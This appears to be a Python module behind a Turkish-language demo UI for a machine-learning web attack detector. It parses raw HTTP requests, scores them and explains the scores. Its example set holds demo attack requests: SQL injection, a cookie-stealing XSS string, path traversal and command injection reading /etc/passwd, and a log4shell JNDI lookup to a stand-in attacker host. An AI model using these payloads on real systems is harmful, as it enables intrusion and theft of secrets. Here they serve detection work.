"""Logic of the Lorica Lab UI (ui/lorica_lab.py): request parsing, scoring, explanation, tables.

Everything here runs on the saved models of this repository only:
baseline-v6 (data/processed/model/baseline-v6/model.joblib) and, when present, Tuna's model of
plan B (data/processed/model/tuna-combo-v6/models.joblib).
"""
from __future__ import annotations

import gzip
import json
import math
import random
import re
import sys
from collections import Counter
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

import numpy as np

ROOT = Path(__file__).resolve().parents[1]
for p in (ROOT, ROOT / "scripts"):
    if str(p) not in sys.path:
        sys.path.insert(0, str(p))

from sklearn.utils import murmurhash3_32  # noqa: E402

from src.fusion.lorica_text import JOINT_DIR, LoricaTextScorer  # noqa: E402
from src.fusion.text_scorer import _efe  # noqa: E402

mf, tm, Splitter = _efe()
import deser_rules as dr  # noqa: E402
import path_rules as pr  # noqa: E402

V6_PATH = ROOT / "data" / "processed" / "model" / "baseline-v6" / "model.joblib"
MODEL_NAMES = {"v6": "v6 (lojistik regresyon, ana model)", "tuna": "Tuna'nın modeli",
               "joint": "Ortak model (v6 + Tuna)"}
_SPACES = re.compile(r"\s\s+")  # HashingVectorizer(analyzer="char") joins white space runs


# --------------------------------------------------------------------------- examples
EXAMPLES = {
    "Normal: ürün arama": (
        "GET /urun/ara?q=kirmizi+ayakkabi&sayfa=2 HTTP/1.1\n"
        "Host: magaza.example.com\n"
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Firefox/133.0\n"
        "Accept: text/html,application/xhtml+xml\n"
        "Cookie: oturum=8f3a2c91d0e4b7a6; dil=tr\n"),
    "Normal: yönetici girişi (yanlış alarm örneği)": (
        "POST /giris HTTP/1.1\n"
        "Host: site.example.com\n"
        "Content-Type: application/x-www-form-urlencoded\n\n"
        "username=admin&password=Guvenli.Parola-2026"),
    "SQL enjeksiyonu (parametre)": (
        "GET /urun?id=1'+OR+'1'='1'+--+ HTTP/1.1\n"
        "Host: magaza.example.com\n"
        "User-Agent: Mozilla/5.0\n"),
    "XSS (parametre)": (
        "GET /ara?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E HTTP/1.1\n"
        "Host: site.example.com\n"),
    "Dizin geçişi (parametre)": (
        "GET /indir?dosya=../../../../etc/passwd HTTP/1.1\n"
        "Host: site.example.com\n"),
    "Komut enjeksiyonu (gövde)": (
        "POST /araclar/ping HTTP/1.1\n"
        "Host: site.example.com\n"
        "Content-Type: application/x-www-form-urlencoded\n\n"
        "adres=127.0.0.1;cat+/etc/passwd"),
    "log4shell (başlık)": (
        "GET / HTTP/1.1\n"
        "Host: site.example.com\n"
        "User-Agent: ${jndi:ldap://saldirgan.example.com/a}\n"),
    "Dosya yoklaması (yol kuralı)": (
        "GET /.env HTTP/1.1\n"
        "Host: site.example.com\n"),
    "Seri nesne, base64 (seri nesne kuralı)": (
        "GET /panel HTTP/1.1\n"
        "Host: site.example.com\n"
        "Cookie: tercih=Tzo4OiJzdGRDbGFzcyI6MTp7czo0OiJ0ZW1hIjtzOjQ6ImtveXUiO30=\n"),
}
EXAMPLE_KEYS = {"normal": "Normal: ürün arama", "admin": "Normal: yönetici girişi (yanlış alarm örneği)",
                "sqli": "SQL enjeksiyonu (parametre)", "xss": "XSS (parametre)",
                "traversal": "Dizin geçişi (parametre)", "cmdi": "Komut enjeksiyonu (gövde)",
                "log4shell": "log4shell (başlık)", "env": "Dosya yoklaması (yol kuralı)",
                "deser": "Seri nesne, base64 (seri nesne kuralı)"}


# --------------------------------------------------------------------------- requests
def parse_raw(text: str) -> dict[str, Any]:
    """A raw HTTP request (request line, headers, empty line, body) as a common-format record."""
    text = text.replace("\r\n", "\n").lstrip("\n")
    head, _, body = text.partition("\n\n")
    lines = [ln for ln in head.split("\n") if ln.strip()]
    if not lines:
        raise ValueError("İstek boş.")
    parts = lines[0].split()
    if len(parts) < 2:
        raise ValueError("İlk satır 'YÖNTEM /yol HTTP/1.1' biçiminde olmalı.")
    headers = []
    for ln in lines[1:]:
        name, sep, value = ln.partition(":")
        if not sep:
            raise ValueError(f"Başlık satırı 'Ad: değer' biçiminde olmalı: {ln!r}")
        headers.append([name.strip(), value.strip()])
    return {"sample_id": "lorica-lab", "source": "lorica-lab", "group": None,
            "method": parts[0].upper(), "request_target": parts[1],
            "http_version": parts[2] if len(parts) > 2 else "HTTP/1.1",
            "headers": headers, "body": body.rstrip("\n"), "label": 0, "meta": {}}


def to_raw(record: dict[str, Any]) -> str:
    """A common-format record as raw request text (for the data page)."""
    first = f"{record.get('method', 'GET')} {record.get('request_target', '/')} " \
            f"{record.get('http_version') or 'HTTP/1.1'}"
    lines = [first] + [f"{n}: {v}" for n, v in record.get("headers") or []]
    body = record.get("body") or ""
    return "\n".join(lines) + ("\n\n" + body if body else "\n")


def split_fields(record: dict[str, Any]) -> list[list[str]]:
    prepared = dict(record)
    prepared.setdefault("label", 0)
    prepared.setdefault("meta", {})
    prepared.setdefault("group", None)
    return [[f["location"], f["name"], f["value"]] for f in Splitter().split(prepared)]


# --------------------------------------------------------------------------- scoring
def load_scorers() -> dict[str, LoricaTextScorer]:
    out = {"v6": LoricaTextScorer(V6_PATH, mode="v6")}
    if (JOINT_DIR / "models.joblib").exists():
        out["tuna"] = LoricaTextScorer(V6_PATH, mode="tuna")
        out["joint"] = LoricaTextScorer(V6_PATH, mode="joint")
    return out


def _score(value: float) -> float | None:
    return None if value <= tm.NO_FIELD or not math.isfinite(value) else float(value)


@dataclass
class Analysis:
    fields: list[list[str]]
    field_scores: dict[str, list[float | None]]
    request_scores: dict[str, float | None]
    thresholds: dict[str, float]
    path_rule: str | None
    deser_rule: tuple | None
    top_field: int | None = None
    extra: dict[str, Any] = field(default_factory=dict)

    def model_alarm(self, key: str) -> bool:
        s = self.request_scores.get(key)
        return s is not None and s > self.thresholds[key]

    @property
    def main_alarm(self) -> bool:
        """The main system: v6 OR path rule OR deserialization rule."""
        return self.model_alarm("v6") or self.path_rule is not None or self.deser_rule is not None


def analyze(record: dict[str, Any], scorers: dict[str, LoricaTextScorer]) -> Analysis:
    fields = split_fields(record)
    field_scores, request_scores, thresholds = {}, {}, {}
    for key, sc in scorers.items():
        field_scores[key] = [_score(sc.batch_margins([[f]])[0]) for f in fields]
        request_scores[key] = _score(sc.batch_margins([fields])[0]) if fields else None
        thresholds[key] = float(sc.threshold)
    v6 = field_scores["v6"]
    scored = [i for i, s in enumerate(v6) if s is not None]
    top = max(scored, key=lambda i: v6[i]) if scored else None
    deser = dr.request_scan(fields)[0] if fields else None
    return Analysis(fields, field_scores, request_scores, thresholds,
                    pr.request_match(fields) if fields else None, deser, top)


# --------------------------------------------------------------------------- explanation
@dataclass
class Explanation:
    text: str                       # the normalized value the model reads
    char_weight: list[float]        # contribution spread over the characters
    grams: list[tuple[str, int, float]]  # (n-gram, count, contribution), largest first
    ngram_part: float
    other_part: float               # location, decoding passes, length
    intercept: float
    score: float                    # decision_function of the value


def explain(location: str, value: str, scorer: LoricaTextScorer) -> Explanation | None:
    """Split the v6 score of one value into n-gram contributions (the model is linear).

    The base64 text that the scorer also tries is not part of this explanation. Returns None
    when the hashing check fails (it should not)."""
    s = scorer.settings
    version = s["norm_version"]
    text, _ = mf.normalize_passes(value, version)
    text = _SPACES.sub(" ", text)
    model = scorer.model
    coef = model.coef_.ravel()
    X = scorer._transform()([(location, value)])
    score = float(model.decision_function(X)[0])
    counts = mf._COUNTER.transform([text])
    cols = dict(zip(counts.indices.tolist(), counts.data.tolist()))
    norm = math.sqrt(sum(v * v for v in cols.values())) or 1.0
    lo, hi = mf.NGRAMS
    occ = [(text[i:i + n], i, n) for n in range(lo, hi + 1) for i in range(len(text) - n + 1)]
    cnt = Counter(g for g, _, _ in occ)
    index = {g: abs(murmurhash3_32(g, seed=0)) % mf.N_HASH for g in cnt}
    check = Counter()
    for g, c in cnt.items():
        check[index[g]] += c
    if any(abs(check[k] - cols.get(k, 0.0)) > 1e-3 for k in set(check) | set(cols)):
        return None
    unit = {g: float(coef[index[g]]) / norm for g in cnt}
    weight = [0.0] * len(text)
    for g, i, n in occ:
        for j in range(i, i + n):
            weight[j] += unit[g] / n
    grams = sorted(((g, c, unit[g] * c) for g, c in cnt.items()), key=lambda t: -t[2])
    ngram_part = float(sum(unit[g] * c for g, c in cnt.items()))
    row = X.tocsr()
    extra_cols = [(j, v) for j, v in zip(row.indices, row.data) if j >= mf.N_HASH]
    other = float(sum(coef[j] * v for j, v in extra_cols))
    return Explanation(text, weight, grams, ngram_part, other, float(model.intercept_[0]), score)


# --------------------------------------------------------------------------- tables
def md_table(path: Path, anchor: str) -> list[list[str]]:
    """The first pipe table after the line that contains anchor (header row first)."""
    lines = path.read_text(encoding="utf-8").splitlines()
    start = next(i for i, ln in enumerate(lines) if anchor in ln)
    rows, seen = [], False
    for ln in lines[start + 1:]:
        if ln.strip().startswith("|"):
            seen = True
            cells = [c.strip() for c in ln.strip().strip("|").split("|")]
            if not all(re.fullmatch(r":?-+:?", c) for c in cells):
                rows.append(cells)
        elif seen:
            break
    return rows


def first_percent(cell: str) -> float | None:
    """'%92,7 / %0,47' or '92.7% / 0.47%' -> 92.7 (the first number)."""
    m = re.search(r"(\d+(?:[.,]\d+)?)", cell)
    return float(m.group(1).replace(",", ".")) if m else None


# --------------------------------------------------------------------------- data samples
def sample_sets() -> dict[str, Path]:
    """Request files that the data page can sample from (only files present on this machine)."""
    out = {}
    cic = ROOT / "data" / "raw" / "yigit-fusion" / "cic-ids-2017-thursday-full" / "requests.jsonl.gz"
    if cic.exists():
        out["CIC-IDS2017 Perşembe"] = cic
    import os
    common = Path(os.environ.get("LORICA_DATA", ROOT / "data" / "processed" / "common"))
    for name, folder in (("CSIC 2010", "csic-2010-v1"), ("SR-BH 2020", "srbh-2020-v1"),
                         ("ECML/PKDD 2007", "ecml-pkdd-2007-v1"), ("ATRDF", "atrdf-v1"),
                         ("ModSec-WP", "modsec-wp-v1"),
                         ("ModSecurity kayıtları", "modsec-logs-v1")):
        f = common / folder / "requests.jsonl.gz"
        if f.exists():
            out[name] = f
    return out


def read_head(path: Path, limit: int = 30000) -> list[dict[str, Any]]:
    out = []
    with gzip.open(path, "rt", encoding="utf-8") as f:
        for i, line in enumerate(f):
            if i >= limit:
                break
            out.append(json.loads(line))
    return out


def is_attack(record: dict[str, Any]) -> bool:
    return int(record.get("label") or 0) == 1


def pick(records: list[dict[str, Any]], attack: bool, rng: random.Random) -> dict[str, Any] | None:
    pool = [r for r in records if is_attack(r) == attack]
    return rng.choice(pool) if pool else None


def label_text(record: dict[str, Any]) -> str:
    if record.get("label_name"):
        return str(record["label_name"])
    types = record.get("attack_types") or []
    return ("Saldırı" + (f" ({', '.join(map(str, types))})" if types else "")) if is_attack(record) \
        else "Normal"


__all__ = ["EXAMPLES", "EXAMPLE_KEYS", "MODEL_NAMES", "Analysis", "Explanation", "analyze",
           "explain", "first_percent", "is_attack", "label_text", "load_scorers", "md_table",
           "parse_raw", "pick", "read_head", "sample_sets", "split_fields", "to_raw", "np"]
